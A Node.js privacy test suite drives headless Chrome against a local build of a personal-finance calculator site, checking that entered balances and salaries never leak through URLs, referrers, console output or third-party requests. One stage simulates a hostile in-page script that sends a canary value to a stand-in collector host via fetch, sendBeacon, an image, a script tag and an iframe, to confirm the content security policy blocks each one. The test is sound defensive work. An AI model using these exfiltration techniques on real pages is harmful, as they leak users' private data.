// Run against a local production build. All external network requests are intercepted.
import assert from "node:assert/strict";
import { spawn } from "node:child_process";
import { mkdtemp, readFile } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { setTimeout as delay } from "node:timers/promises";

const origin = new URL(process.argv[2] ?? "http://localhost:3036").origin;
assert(["localhost", "127.0.0.1"].includes(new URL(origin).hostname), "Use a local candidate");
const profile = await mkdtemp(join(tmpdir(), "cmc-v4-"));
const chromePath =
  process.env.CHROME_PATH ??
  (process.platform === "win32"
    ? "C:/Program Files/Google/Chrome/Application/chrome.exe"
    : "google-chrome");
const browser = spawn(
  chromePath,
  [
    "--headless",
    "--no-first-run",
    "--disable-background-networking",
    "--remote-debugging-port=0",
    `--user-data-dir=${profile}`,
    "about:blank",
  ],
  { stdio: "ignore", windowsHide: true },
);

const canaries = /721943|829513|934137|517281|627491|636017|817441|914513|487211|V4SyntheticCard/;
const report = {
  checks: [],
  external: [],
  legacyDocuments: [],
  sanitizedRedirects: [],
  unexpectedFirstParty: [],
  consoleLeaks: [],
  referrerLeaks: [],
};
const card = "/debt/credit-card-payoff-calculator";
const mortgage = "/mortgage/mortgage-payoff-calculator";
const cardLegacy = card + "?%62alance=721943&apr=19&utm_source=privacy&gclid=synthetic#faq";
let launchError;
let ws;
browser.on("error", (error) => {
  launchError = error;
});

try {
  let target;
  for (let attempt = 0; !target && attempt < 60; attempt++) {
    if (launchError) throw launchError;
    try {
      const port = (await readFile(join(profile, "DevToolsActivePort"), "utf8")).split("\n")[0];
      target = (await (await fetch(`http://127.0.0.1:${port}/json/list`)).json()).find(
        ({ type }) => type === "page",
      );
    } catch {
      await delay(160);
    }
  }
  assert(target, "Chrome debugging endpoint unavailable");
  ws = new WebSocket(target.webSocketDebuggerUrl);
  await new Promise((resolve, reject) => {
    ws.onopen = resolve;
    ws.onerror = reject;
  });

  let sequence = 0;
  let stage = "";
  const pending = new Map();
  const send = (method, params = {}) =>
    new Promise((resolve, reject) => {
      const id = ++sequence;
      const timeout = setTimeout(() => {
        pending.delete(id);
        reject(Error(`CDP timed out at ${method}`));
      }, 15000);
      pending.set(id, (message) => {
        clearTimeout(timeout);
        if (message.error) reject(Error(message.error.message));
        else resolve(message.result);
      });
      ws.send(JSON.stringify({ id, method, params }));
    });
  const evaluate = async (expression) => {
    const result = await send("Runtime.evaluate", {
      expression,
      returnByValue: true,
      awaitPromise: true,
    });
    if (result.exceptionDetails) throw Error(result.result.description);
    return result.result.value;
  };
  async function waitFor(expression) {
    for (let i = 0; i < 80; i++) {
      try {
        if (await evaluate(expression)) return;
      } catch {
        // The previous document can be replaced between polls.
      }
      await delay(125);
    }
    throw Error(`Timed out during ${stage}: ${expression}`);
  }

  const decoded = (value) => {
    let text = String(value ?? "");
    for (let i = 0; i < 3; i++) {
      try {
        const next = decodeURIComponent(text);
        if (next === text) break;
        text = next;
      } catch {
        break;
      }
    }
    return text;
  };
  const interceptErrors = [];
  ws.onmessage = ({ data }) => {
    const message = JSON.parse(data);
    if (message.id) {
      pending.get(message.id)?.(message);
      pending.delete(message.id);
    }
    if (
      message.method === "Runtime.consoleAPICalled" ||
      message.method === "Runtime.exceptionThrown"
    ) {
      if (canaries.test(decoded(JSON.stringify(message.params)))) report.consoleLeaks.push(stage);
    }
    if (message.method !== "Fetch.requestPaused") return;
    const { request, requestId, resourceType } = message.params;
    const url = new URL(request.url);
    const body =
      request.postData ??
      (request.postDataEntries ?? [])
        .map(({ bytes }) => Buffer.from(bytes ?? "", "base64").toString())
        .join("");
    const referer = Object.entries(request.headers).find(([key]) => /^referer$/i.test(key))?.[1];
    const flags = [url.href, body, referer].map((value) => canaries.test(decoded(value)));
    const capture = {
      stage,
      host: url.hostname,
      path: url.pathname,
      privateUrl: flags[0],
      privateBody: flags[1],
      privateReferrer: flags[2],
    };
    if (flags[2]) report.referrerLeaks.push(capture);
    if (url.origin !== origin) {
      report.external.push(capture);
      void send("Fetch.failRequest", { requestId, errorReason: "BlockedByClient" }).catch((error) =>
        interceptErrors.push(String(error)),
      );
      return;
    }
    if (flags[0] || flags[1]) {
      const expected = stage.startsWith("legacy ") && resourceType === "Document" && !flags[1];
      (expected ? report.legacyDocuments : report.unexpectedFirstParty).push(capture);
    }
    void send("Fetch.continueRequest", { requestId }).catch((error) =>
      interceptErrors.push(String(error)),
    );
  };

  await send("Page.enable");
  await send("Network.enable");
  await send("Runtime.enable");
  await send("Fetch.enable", { patterns: [{ urlPattern: "*" }] });
  await send("Browser.grantPermissions", {
    origin,
    permissions: ["clipboardReadWrite", "clipboardSanitizedWrite"],
  });
  await send("Page.addScriptToEvaluateOnNewDocument", {
    source: `window.v4Fixture = Math.random();
      window.v4Violations = [];
      document.addEventListener("securitypolicyviolation", ({effectiveDirective}) => window.v4Violations.push(effectiveDirective));
      const consent = new URLSearchParams(location.search).get("utm_content");
      if (consent === "denied" || consent === "granted") {
        const value = consent;
        window.dataLayer = [["consent", "default", { analytics_storage: value, ad_storage: value }]];
      }`,
  });
  const rootResponse = await fetch(origin + "/");
  assert.match(rootResponse.headers.get("content-security-policy") ?? "", /connect-src 'self'/);
  assert.equal(rootResponse.headers.get("referrer-policy"), "no-referrer");

  const control = (label) =>
    `Array.from(document.querySelectorAll("label")).find(e=>e.textContent.trim()===${JSON.stringify(label)})?.control`;
  const button = (label) =>
    `Array.from(document.querySelectorAll("button")).find(e=>e.textContent.trim()===${JSON.stringify(label)})`;
  const fieldValue = (label) => `${control(label)}?.value?.replaceAll(",","")`;
  const legacy = async (path, label, defaultValue) => {
    stage = `legacy ${path.split("?")[0]}`;
    const legacyUrl = new URL(path, origin);
    const response = await fetch(legacyUrl, { redirect: "manual" });
    const destination = new URL(response.headers.get("location"), origin);
    assert.equal(response.status, 307);
    assert.equal(response.headers.get("cache-control"), "private, no-store");
    assert.equal(response.headers.get("referrer-policy"), "no-referrer");
    assert.equal(destination.searchParams.get("cmc_reenter"), "1");
    assert(!canaries.test(decoded(destination.href)), "Redirect contains private input");
    assert.equal((await fetch(destination, { redirect: "manual" })).status, 200);
    report.sanitizedRedirects.push(destination.pathname);
    const navigation = await send("Page.navigate", { url: origin + path });
    assert(!navigation.errorText, navigation.errorText);
    await waitFor(`location.pathname===${JSON.stringify(destination.pathname)} &&
      ${fieldValue(label)}===${JSON.stringify(defaultValue)} &&
      new URLSearchParams(location.search).get("cmc_reenter")==="1" &&
      document.body.textContent.includes("Please re-enter your values.")`);
    report.checks.push(stage);
  };
  const enter = async (label, value) => {
    await evaluate(`(() => { const c=${control(label)}; c.focus(); c.select(); })()`);
    await send("Input.insertText", { text: value });
    await waitFor(`${control(label)}?.value?.replaceAll(",","")===${JSON.stringify(value)}`);
  };

  await legacy(cardLegacy, "Card balance", "6000");
  assert.equal(
    await evaluate("location.search+location.hash"),
    "?utm_source=privacy&gclid=synthetic&cmc_reenter=1#faq",
  );
  const documentId = await evaluate("window.v4Fixture");
  stage = "input edit and copy";
  await enter("Card balance", "-1");
  assert.equal(await evaluate(`${control("Card balance")}.getAttribute("aria-invalid")`), "true");
  await enter("Card balance", "829513");
  assert.equal(
    await evaluate("location.search+location.hash"),
    "?utm_source=privacy&gclid=synthetic&cmc_reenter=1#faq",
  );
  await evaluate(`${button("Copy link")}.click()`);
  await waitFor(`Boolean(${button("Link copied")})`);
  const copied = new URL(await evaluate("navigator.clipboard.readText()"));
  assert.equal(copied.pathname, card);
  assert.equal(copied.searchParams.get("utm_source"), "privacy");
  assert.equal(copied.search, "?utm_source=privacy&gclid=synthetic");
  assert.equal(
    new URLSearchParams(new URLSearchParams(copied.hash.slice(1)).get("calc")).get("balance"),
    "829513",
  );
  report.checks.push(stage);

  stage = "client navigation and back/forward";
  await evaluate(`document.querySelector('header a[href="/"]').click()`);
  await waitFor('location.pathname==="/" && Boolean(document.querySelector("main h1"))');
  assert.equal(await evaluate("window.v4Fixture"), documentId);
  await evaluate("history.back()");
  await waitFor(
    `location.pathname===${JSON.stringify(card)} && ${control("Card balance")}?.value.replaceAll(",","")==="829513"`,
  );
  await evaluate("history.forward()");
  await waitFor('location.pathname==="/"');
  await evaluate("history.back()");
  await waitFor(
    `location.pathname===${JSON.stringify(card)} && ${control("Card balance")}?.value.replaceAll(",","")==="829513"`,
  );
  report.checks.push(stage);

  stage = "refresh, explicit share and reset";
  await send("Page.reload");
  await waitFor(
    `window.v4Fixture!==${documentId} && ${control("Card balance")}?.value.replaceAll(",","")==="829513"`,
  );
  await send("Page.navigate", { url: copied.href });
  await waitFor(
    `!location.hash && ${control("Card balance")}?.value.replaceAll(",","")==="829513"`,
  );
  await evaluate(`${button("Reset")}.click()`);
  await waitFor(`${control("Card balance")}?.value.replaceAll(",","")!=="829513"`);
  report.checks.push(stage);

  await legacy(mortgage + "?balance=934137&utm_content=granted", "Loan balance", "250000");
  assert.equal(await evaluate("window.dataLayer[0][2].ad_storage"), "granted");
  await legacy("/salary/salary-to-hourly-calculator?salary=517281", "Annual salary", "60000");
  await legacy("/salary/paycheck-calculator/%74exas?pay=627491", "Gross pay per year", "60000");
  await legacy(
    "/debt/debt-snowball-calculator?debts=" + encodeURIComponent("V4SyntheticCard~636017~19~65000"),
    "Name",
    "Credit card",
  );
  await legacy(
    "/loans/car-loan-calculator/texas?price=817441&utm_content=denied&no_track=1",
    "Vehicle price",
    "35000",
  );
  assert.equal(await evaluate("window.dataLayer[0][2].ad_storage"), "denied");
  await waitFor(`Boolean(${button("Tracking off")}) && !location.search.includes("no_track")`);
  stage = "persisted preference across documents";
  await send("Page.navigate", { url: origin + "/" });
  await waitFor(`Boolean(${button("Tracking off")})`);
  await send("Page.navigate", { url: origin + "/?no_track=0" });
  await waitFor(
    'localStorage.getItem("cmc_no_track")===null && !location.search.includes("no_track")',
  );
  await send("Page.reload");
  await waitFor("Boolean(document.querySelector('main h1'))");
  assert.equal(await evaluate(`Boolean(${button("Tracking off")})`), false);
  report.checks.push(stage);

  const fragment = async (path, label, key, raw, value = raw) => {
    stage = `fragment ${path}`;
    const hash = new URLSearchParams({ calc: new URLSearchParams({ [key]: raw }).toString() });
    await send("Page.navigate", { url: `${origin}${path}#${hash}` });
    await waitFor(`location.pathname===${JSON.stringify(path)} && !location.hash &&
      ${fieldValue(label)}===${JSON.stringify(value)} && !location.search`);
    report.checks.push(stage);
  };
  await fragment(mortgage, "Loan balance", "balance", "934137");
  await fragment("/salary/salary-to-hourly-calculator", "Annual salary", "salary", "517281");
  await fragment("/salary/paycheck-calculator/texas", "Gross pay per year", "pay", "627491");
  await fragment("/loans/car-loan-calculator/texas", "Vehicle price", "price", "817441");
  await fragment(
    "/debt/debt-snowball-calculator",
    "Name",
    "debts",
    "V4SyntheticCard~636017~19~65000",
    "V4SyntheticCard",
  );

  stage = "client-side legacy cleanup";
  await evaluate('history.pushState({}, "", "?debts=V4SyntheticCard&gclid=synthetic")');
  await waitFor(`location.search==="?gclid=synthetic&cmc_reenter=1" &&
    ${fieldValue("Name")}!=="V4SyntheticCard" &&
    document.body.textContent.includes("Please re-enter your values.")`);
  report.checks.push(stage);

  stage = "guide preset fragment";
  await send("Page.navigate", { url: origin + "/mortgage/mortgage-calculator-uk" });
  await waitFor("Boolean(document.querySelector('a[href*=\"#calc=price%3D75000\"]'))");
  await evaluate("document.querySelector('a[href*=\"#calc=price%3D75000\"]').click()");
  await waitFor(
    '!location.hash && [...document.querySelectorAll("main input")].some(e=>e.value.replaceAll(",","")==="75000")',
  );
  report.checks.push(stage);

  stage = "editable hero fragment";
  await send("Page.navigate", { url: origin + "/" });
  await waitFor(`Boolean(${control("Amount")})`);
  await enter("Amount", "914513");
  await evaluate(
    `Array.from(document.querySelectorAll('main a')).find(e=>e.textContent.includes('See full breakdown')).click()`,
  );
  await waitFor(`location.pathname==="/loans/loan-calculator" &&
    !location.hash && Array.from(document.querySelectorAll("input")).some(c=>c.value.replaceAll(",","")==="914513")`);
  report.checks.push(stage);

  stage = "already-running script egress probe";
  // Simulate an in-document script using the browser APIs a previously loaded tag could use.
  await evaluate(`(() => {
    const address = "https://example.invalid/collector";
    fetch(address, {method:"POST",mode:"no-cors",body:"487211"}).catch(()=>{});
    navigator.sendBeacon(address, "487211");
    const pixel = new Image();
    pixel.src = address + "?balance=487211";
    document.body.append(pixel);
    const script = document.createElement("script");
    script.src = address + ".js?balance=487211";
    document.head.append(script);
    const frame = document.createElement("iframe");
    frame.src = address + "?balance=487211";
    document.body.append(frame);
  })()`);
  await waitFor(
    '["connect-src","img-src","script-src-elem","frame-src"].every(d=>window.v4Violations.includes(d))',
  );
  report.blockedByPolicy = await evaluate("Array.from(new Set(window.v4Violations))");
  report.checks.push(stage);

  stage = "responsive keyboard checks";
  for (const width of [320, 390, 768, 1280]) {
    await send("Emulation.setDeviceMetricsOverride", {
      width,
      height: 844,
      deviceScaleFactor: 1,
      mobile: width < 768,
    });
    await delay(150);
    assert(
      await evaluate("document.documentElement.scrollWidth<=innerWidth+1"),
      `overflow at ${width}px`,
    );
  }
  await evaluate(`${button("Copy link")}.focus()`);
  await send("Input.dispatchKeyEvent", {
    type: "keyDown",
    key: "Tab",
    code: "Tab",
    windowsVirtualKeyCode: 9,
  });
  assert.equal(await evaluate("document.activeElement.textContent.trim()"), "Reset");
  report.checks.push(stage);

  assert.deepEqual(report.external, [], "No third-party transport may reach the network boundary");
  assert.deepEqual(
    report.unexpectedFirstParty,
    [],
    "Ledger includes an unexpected private request",
  );
  assert.deepEqual(report.referrerLeaks, [], "Private HTTP referrer observed");
  assert.deepEqual(report.consoleLeaks, [], "Private value observed in a console or error");
  assert.deepEqual(interceptErrors, []);
} catch (error) {
  console.error(error);
  process.exitCode = 1;
} finally {
  ws?.close();
  browser.kill();
  await new Promise((done) => process.stdout.write(JSON.stringify(report, null, 2) + "\n", done));
}
process.exit(process.exitCode ?? 0);
